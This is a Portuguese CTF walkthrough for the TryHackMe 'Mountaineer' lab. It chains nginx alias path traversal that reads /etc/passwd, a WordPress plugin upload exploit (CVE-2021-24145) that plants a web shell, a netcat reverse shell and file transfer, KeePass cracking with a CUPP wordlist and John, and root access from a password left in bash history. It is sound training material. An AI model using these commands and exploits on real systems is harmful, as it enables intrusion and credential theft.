# Mountaineer - guia de resolução

Sala: [Mountaineer](https://tryhackme.com/room/mountaineerlinux) · Tipo: Challenge · Dificuldade: Hard

Use uma Kali local conectada à VPN do TryHackMe e inicie somente a Lab Machine. Substitua `<IP>` pelo endereço da instância e `<KALI_IP>` pelo endereço da interface VPN. A cadeia passa por uma configuração incorreta do nginx, uma caixa de correio, um plugin WordPress, um cofre KeePass e o histórico de comandos de um usuário.

## 1. Encontrar o WordPress e o vhost de correio

```bash
nmap -Pn -sC -sV -p 22,80 <IP>
feroxbuster -u http://<IP>/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

O servidor raiz mostra a página padrão do nginx, mas a enumeração encontra `/wordpress/`. Acrescente `mountaineer.thm` ao `/etc/hosts` da Kali, associado ao IP atual. No WordPress, examine os autores e identifique a instalação do plugin `modern-events-calendar-lite`. A versão pode ser verificada no `readme.txt` do plugin ou com `wpscan`:

```bash
wpscan --url http://mountaineer.thm/wordpress/ --enumerate u,ap
curl -s http://mountaineer.thm/wordpress/wp-content/plugins/modern-events-calendar-lite/readme.txt | grep -i 'stable tag'
```

O caminho `/wordpress/images/` corresponde a um `alias` do nginx configurado sem a barra final adequada. Teste a travessia com `curl`, que preserva o caminho enviado:

```bash
curl --path-as-is http://mountaineer.thm/wordpress/images../etc/passwd
curl --path-as-is http://mountaineer.thm/wordpress/images../etc/nginx/sites-available/default
```

A configuração revela o vhost `adminroundcubemail.mountaineer.thm`. Adicione também esse nome ao `/etc/hosts`, apontando para o mesmo IP.

## 2. Obter uma sessão WordPress

Entre em `http://adminroundcubemail.mountaineer.thm/` com o usuário `K2` e a senha igual ao nome do usuário. O blog e a enumeração do WordPress apontam para essa conta; a senha simples serve para a caixa Roundcube. Leia a mensagem recebida de `Nanga`: ela contém a senha do WordPress de `K2`. Se a senha da mensagem não funcionar no WordPress, solicite a redefinição em `/wordpress/wp-login.php?action=lostpassword`, abra o link enviado à caixa de correio e defina uma nova senha. Guarde a senha usada somente durante o laboratório.

Confirme o acesso ao painel em `http://mountaineer.thm/wordpress/wp-admin/`. A versão `5.16.2` do `modern-events-calendar-lite` permite upload de PHP por usuário autenticado (CVE-2021-24145). Uma implementação de referência está no [Exploit-DB 50082](https://www.exploit-db.com/exploits/50082). Revise o código do PoC antes de executá-lo:

```bash
searchsploit -m 50082
python3 50082.py -T mountaineer.thm -P 80 -U /wordpress/ -u k2 -p '<SENHA_WORDPRESS>'
```

O PoC informa o endereço do web shell em `wp-content/uploads/shell.php`. Abra-o e execute `id` para confirmar `www-data`. Para obter um terminal interativo, inicie `nc -lvnp 4444` na Kali e faça o shell chamar `bash` de volta para `<KALI_IP>:4444`. Em seguida, melhore o terminal com:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

## 3. Abrir o cofre KeePass

A senha da caixa de correio também permite `su k2`. Examine a mensagem enviada por K2 sobre `lhotse` e o arquivo KeePass acessível na pasta desse usuário:

```bash
su k2
cat /home/k2/mail/Sent
ls -l /home/lhotse/Backup.kdbx
```

Transfira o arquivo para a Kali. Em um terminal local, execute `nc -lvnp 4445 > Backup.kdbx`; no terminal do alvo, execute `nc <KALI_IP> 4445 < /home/lhotse/Backup.kdbx`. Compare os hashes SHA-256 nas duas máquinas para confirmar a cópia.

A mensagem `Sent` fornece os dados necessários para uma lista direcionada com `cupp -i`: primeiro nome **Mount**, sobrenome **Lhotse**, apelido **MrSecurity**, nascimento **18051956**, animal **Lhotsy** e empresa **BestMountainsInc**. Deixe vazios os demais campos e responda negativamente às opções extras. Gere o hash KeePass e teste a lista criada:

```bash
cupp -i
keepass2john Backup.kdbx > backup.hash
john --wordlist=mount.txt backup.hash
john --show backup.hash
```

O nome do arquivo gerado pelo CUPP depende dos dados inseridos; use esse nome no parâmetro `--wordlist`. Abra `Backup.kdbx` no KeePassXC com a senha recuperada pelo John e localize a entrada de `kangchenjunga`. A senha dessa entrada permite entrar como o usuário e ler a primeira flag:

```bash
su kangchenjunga
cat /home/kangchenjunga/local.txt
```

Resposta: `97a...`

## 4. Examinar o histórico e obter a segunda flag

Na pasta de `kangchenjunga`, leia `mynotes.txt` e `.bash_history`. A nota indica que `root` usava essa conta; o histórico contém uma tentativa de `su root` digitada incorretamente e, na linha seguinte, o texto que deveria ter sido fornecido como senha. Use esse valor somente na instância do laboratório:

```bash
cat /home/kangchenjunga/mynotes.txt
cat /home/kangchenjunga/.bash_history
su root
find /root -maxdepth 1 -type f -name '*.txt' -print
cat /root/root.txt
```

Se o nome do arquivo final diferir, use o resultado de `find` para localizá-lo. Após verificar as respostas, encerre a Lab Machine e remova a cópia local do cofre.

Resposta: `a41...`

## Perguntas e respostas mascaradas

| # | Pergunta | Resposta mascarada |
| --- | --- | --- |
| 1 | What is the local.txt flag? | `97a...` |
| 2 | What is the root.txt flag? | `a41...` |

## Arquivos auxiliares

`Backup.kdbx`, `backup.hash` e a lista gerada pelo CUPP são arquivos temporários obtidos durante a resolução. Nenhum script auxiliar fixo deste repositório é necessário.

## Referências técnicas

- [CVE-2021-24145 no NVD](https://nvd.nist.gov/vuln/detail/CVE-2021-24145)
- [PoC 50082 no Exploit-DB](https://www.exploit-db.com/exploits/50082)
